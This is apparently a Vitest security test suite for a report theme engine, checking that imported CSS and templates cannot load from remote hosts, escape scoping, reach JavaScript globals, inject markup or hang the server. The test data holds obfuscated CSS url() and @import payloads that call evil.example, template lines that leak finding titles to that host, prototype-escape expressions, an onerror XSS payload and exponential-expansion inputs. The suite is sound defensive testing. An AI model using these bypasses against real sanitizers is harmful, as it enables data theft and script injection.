// @vitest-environment happy-dom
import { describe, expect, it } from "vitest";
import { createSSRApp, h, type VNodeChild } from "vue";
import { renderToString } from "vue/server-renderer";
import { SAMPLE_DOCUMENT, SAMPLE_META, SAMPLE_REPORT_DATA, THEME_CODE_FORMAT, parseThemeTokens, type ThemeCode } from "@flawtrail/core";
import { BUILTIN_COMPONENTS, DocumentBody, checkThemeCode, createRenderContext } from "../src/index";
import { compileCustomTemplate, sanitizeComponentCss } from "../src/custom/index";
import { sanitizeStyle } from "../src/custom/css";
import { compileCssTemplate } from "../src/theme/css-template";
import { pageTemplates, renderThemeDocument, themeCodeCss } from "../src/theme/engine";
import { stopwatch } from "../../core/test/worked";

// Attacks on the template engine. Themes can be imported, so their code is
// treated as hostile: it must not run, reach another site, restyle the app
// or hang the server.

const pack = (templates: Record<string, string>, styles = "") => ({ format: THEME_CODE_FORMAT, templates, styles, settings: { groups: [] } }) as ThemeCode;
const context = (code: ThemeCode) => createRenderContext({ tokens: parseThemeTokens({ code }), meta: SAMPLE_META, report: SAMPLE_REPORT_DATA, components: BUILTIN_COMPONENTS });
const ssr = (nodes: () => VNodeChild) => renderToString(createSSRApp({ render: () => h("div", [nodes()]) }));
const page = { index: 1, kind: "body" as const, number: 1, total: 2 };
const header = (template: string) => (pageTemplates(context(pack({ header: template })), SAMPLE_DOCUMENT)("header", page) as HTMLElement[]).map((n) => n.outerHTML).join("");
const check = (code: ThemeCode) => checkThemeCode(parseThemeTokens({ code }), BUILTIN_COMPONENTS.map((c) => c.name));
const quick = (ms: number, f: () => void) => {
  const worked = stopwatch();
  f();
  expect(worked()).toBeLessThan(ms);
};

describe("theme and component CSS", () => {
  it.each([
    "a{background:url(https://evil.example/x)}",
    "a{background:url('//evil.example/x')}",
    "a{background:u\\rl(https://evil.example/x)}",
    "a{background:\\75rl(https://evil.example/x)}",
    "a{background:ur/**/l(https://evil.example/x)}",
    "a{background:urexpression(l(https://evil.example/x)}",
    "a{background:u<rl(https://evil.example/x)}",
    'a{background:url("https://evil.example/x',
    "a{background:url( https://evil.example/x",
    'a{background:image-set("https://evil.example/x" 1x)}',
    'a{background:IMAGE-SET(url("data:image/png,)") 1x, "https://evil.example/x" 2x)}',
    'a{background:-webkit-image-set("https://evil.example/x" 1x)}',
    'a{background:src("https://evil.example/x")}',
    "@im/**/port 'https://evil.example/x';",
    "@\\69mport 'https://evil.example/x';",
    "@import url(https://evil.example/x) screen;",
    "@font-face{font-family:x;src:url(https://evil.example/x)}",
    "a{background:url(/api/assets/../auth/evil.example)}",
    "a{background:u)rl(https://evil.example/x)}",
    "@im)port 'https://evil.example/x';",
  ])("loads nothing from elsewhere: %s", (css) => {
    // "ur l(…)" and "75rl(…)" may stay: to a browser they are no url().
    expect(sanitizeComponentCss(css)).not.toMatch(/(?<![\w-])(url|src|(-webkit-)?image-set)\([^)]*evil|@import|@font-face/i);
  });

  it("keeps uploaded and inline images, strings and ordinary rules", () => {
    const css = `.a{background:url("/api/assets/ab-1?pt=x.y");content:"{ } ; url("}.b{mask:url(#m);background:url(data:image/png;base64,AA==)}@media print{.c{position:relative;width:calc(1px + (2px*3))}}`;
    const out = sanitizeComponentCss(css);
    expect(out).toContain('url("/api/assets/ab-1?pt=x.y")');
    expect(out).toContain('content:"{ } ; url("');
    expect(out).toContain('url("#m")');
    expect(out).toContain('url("data:image/png;base64,AA==")');
    expect(out).toContain("@media print{.c{position:relative;width:calc(1px + (2px*3))}}");
    expect(sanitizeComponentCss(out)).toBe(out);
  });

  it("can't close the block around it", () => {
    for (const css of ['a{content:"{"}} body{display:none}', "a{content:'{'}}} body{x:y}", "a{b:url({)}} body{x:y}", "a[x='{']{}} body{x:y}", "a{/*{*/}} body{x:y}", "a{b:(}} body{x:y}", "} } body{x:y}", 'a{content:"\n{"}}} body{x:y}']) {
      const plain = sanitizeComponentCss(css).replace(/"[^"\n]*"|'[^'\n]*'/g, "");
      let depth = 0;
      for (const c of plain) {
        depth += c === "{" ? 1 : c === "}" ? -1 : 0;
        expect(depth, css).toBeGreaterThanOrEqual(0);
      }
      expect(depth, css).toBe(0);
    }
    expect(themeCodeCss(context(pack({}, "a{color:red}")))!.css).toMatch(/^@scope \(\.sk-doc\[data-theme-code="\w+"\]\) \{/);
  });

  it("starts no comment that wasn't there", () => {
    // Dropping what stands between / and * would hide the closing brackets from the browser.
    for (const css of ["a{}/)* { { */ } } body::after{position:fixed}", "a{}//**/* { { */ } } body::after{position:fixed}", "a{}/]}* { */ }} body::after{position:fixed}"]) expect(sanitizeComponentCss(css)).not.toContain("/*");
    expect(sanitizeComponentCss("a{posi)tion:fixed}")).not.toContain("position");
    expect(sanitizeComponentCss(".a/* x */.b{top:0}")).toBe(".a.b{top:0}");
  });

  it("can't float over the app", () => {
    expect(sanitizeComponentCss("a{position : FIXED;color:red}")).toBe("a{position:static;color:red}");
    expect(sanitizeComponentCss("a{--p:fixed;position:var(--p)}")).toBe("a{--p:fixed;position:static}");
    expect(sanitizeComponentCss("a{posi/**/tion:absolute}.position:hover{top:0}")).toContain(".position:hover{top:0}");
    expect(sanitizeStyle([{ position: "fixed", top: 0 }, "position:fixed"])).toEqual([{ position: "static", top: 0 }, "position:static"]);
    // A name that is more than a name.
    expect(sanitizeStyle({ "color:red;position": "fixed", "x:y;inset": 0, " position": "fixed", "--own": "1", "-webkit-hyphens": "auto", borderTop: "0" })).toEqual({ "--own": "1", "-webkit-hyphens": "auto", borderTop: "0" });
  });

  it("stays fast on hostile input", () => {
    for (const s of ["url(", "@font-face{", "image-set(", "/*", "@import ", '"', "((((", "expression  "]) quick(5_000, () => sanitizeComponentCss(s.repeat(500_000 / s.length), 1e6));
    for (const s of [" ", "\n", " as ", " as x "]) quick(5_000, () => compileCssTemplate(`{{#each${s.repeat(200_000 / s.length)}y}}{{/each}}`));
  });
});

describe("templates", () => {
  it("print no address that loads by itself from elsewhere", () => {
    const html = header(`<div class="sk-page-header">
      <img :src="'https://evil.example/?d=' + findings[0].title"><img :src="'//evil.example/' + mode"><img :src="'/\\\\evil.example/' + mode"><img :srcset="'https://evil.example/' + mode + ' 1x'"><img :src="'/api/evil/' + mode">
      <p :style="'background:url(https://evil.example/' + findings[0].title + ')'">x</p><p :style="{ backgroundImage: 'url(https://evil.example/c)' }">x</p>
      <p style="background:url(https://evil.example/d)">x</p>
      <svg><rect :fill="'url(https://evil.example/e)'" mask="url(https://evil.example/f)"/></svg>
      <img src="/api/assets/ok1"></div>`);
    expect(html).not.toContain("evil");
    expect(html).toContain("/api/assets/ok1");
    expect(html.match(/<img/g)).toHaveLength(6);
    expect(compileCustomTemplate('<img src="https://evil.example/x.png">').ok).toBe(false);
    expect(compileCustomTemplate('<img src="//evil.example/x.png">').ok).toBe(false);
    expect(compileCustomTemplate('<img src="/api/engagements">').ok).toBe(false);
    expect(compileCustomTemplate('<a href="https://ok.example">x</a>').ok).toBe(true);
  });

  it("style nothing more by writing it another way", () => {
    for (const style of [`STYLE="position:fixed;background:url(https://evil.example/x)"`, `:Style="'position:fixed;background:url(https://evil.example/x)'"`]) {
      const html = header(`<div class="sk-page-header"><p ${style}>x</p></div>`);
      expect(html).not.toMatch(/fixed|evil/i);
      expect(html).toContain("static");
    }
  });

  it("can't stand in for the page's own globals or hold on to a page a link opens", () => {
    const html = header(`<div class="sk-page-header"><i id="__FLAWTRAIL_READY">x</i><i :name="'__' + 'x'">x</i><a href="https://a.example" target="w">x</a></div>`);
    expect(html).not.toContain("__");
    expect(html).toContain('rel="noopener noreferrer"');
  });

  it.each([
    "''.constructor", "({}).__proto__", "findings['const' + 'ructor']", "findings.map.call", "window", "globalThis.fetch('/')", "[].filter.constructor('x')()", "tokens?.['__pro' + 'to__']",
  ])("reach nothing outside their data: %s", (expr) => {
    const r = compileCustomTemplate(`<p>{{ ${expr} }}</p>`);
    if (r.ok) expect(header(`<div class="sk-page-header">{{ ${expr} }}</div>`)).toMatch(/isn't allowed|cannot read/);
  });

  const twice = "[0]" + ".map(a => [a, a])".repeat(40);
  it.each([
    ["text", `{{ ${twice} }}`],
    ["comparison", `{{ ${twice} == "x" }}`],
    ["arithmetic", `{{ ${twice} * 1 }}`],
    ["string()", `{{ string(${twice}) }}`],
    ["join()", `{{ ${twice}.join("") }}`],
    ["sort()", `{{ [${twice}, ${twice}].sort().length }}`],
    ["flatMap()", `{{ [0]${".flatMap(a => [a, a])".repeat(40)}.length }}`],
    ["upper()", `{{ upper(${twice}) }}`],
    ["class", `<p :class="${twice}">x</p>`],
    ["style", `<p :style="${twice}">x</p>`],
    ["a component's props", `<callout :title="${twice}" />`],
    ["replaceAll()", `{{ ["aaaaaaaaaa"].map(s => s.replaceAll("a", s)).map(s => s.replaceAll("a", s)).map(s => s.replaceAll("a", s)).map(s => s.replaceAll("a", s))[0].length }}`],
    ["code", `<pre v-for="i in 1000"><template v-for="j in 1000"><report-code language="json" :content="string(findings) + string(findings)" /></template></pre>`],
  ])("can't hang the server through %s", (_, body) => {
    quick(8_000, () => check(pack({ header: `<div class="sk-page-header"><template v-for="i in 1000">${body.startsWith("<") ? body : `<p>${body}</p>`}</template></div>` })));
  });

  it("stops the check after its time is up, whatever the templates do", () => {
    const slow = `<div><template v-for="i in 1000"><p v-for="j in 1000" v-show="upper(tokens.colors.primary).length + findings.map(f => f.title).join('').length > i">x</p></template></div>`;
    quick(8_000, () => expect(check(pack({ header: slow, footer: slow, background: slow, finding: slow })).length).toBeGreaterThan(0));
  });

  it("reports a flood of mistakes quickly", () => {
    quick(5_000, () => expect(compileCustomTemplate("<a>".repeat(20_000) + "</b>".repeat(16_000), { maxBytes: 1e6 }).ok).toBe(false));
  });
});

describe("report content", () => {
  it("shows uploaded and inline images only", async () => {
    const image = (src: string) => ({ type: "image", attrs: { src } });
    const doc = { type: "doc", content: ["https://evil.example/a.png", "//evil.example/b.png", "/\\evil.example/c.png", "/api/assets/ok1", "data:image/png;base64,AA=="].map(image) };
    const html = await ssr(() => h(DocumentBody, { doc, ctx: context(pack({})) }));
    expect(html).not.toContain("evil");
    expect(html).toContain("/api/assets/ok1");
    expect(html).toContain("data:image/png");
  });

  it("escapes markup in findings a theme prints", async () => {
    const ctx = context(pack({ document: `<report-page><h1>{{ findings[0].title }}</h1><p :title="findings[0].title">x</p></report-page>` }));
    ctx.report.findings[0] = { ...ctx.report.findings[0]!, title: `"><img src=x onerror=alert(1)>` };
    const titles = await ssr(() => renderThemeDocument(ctx, SAMPLE_DOCUMENT));
    expect(titles).not.toContain("<img");
  });
});
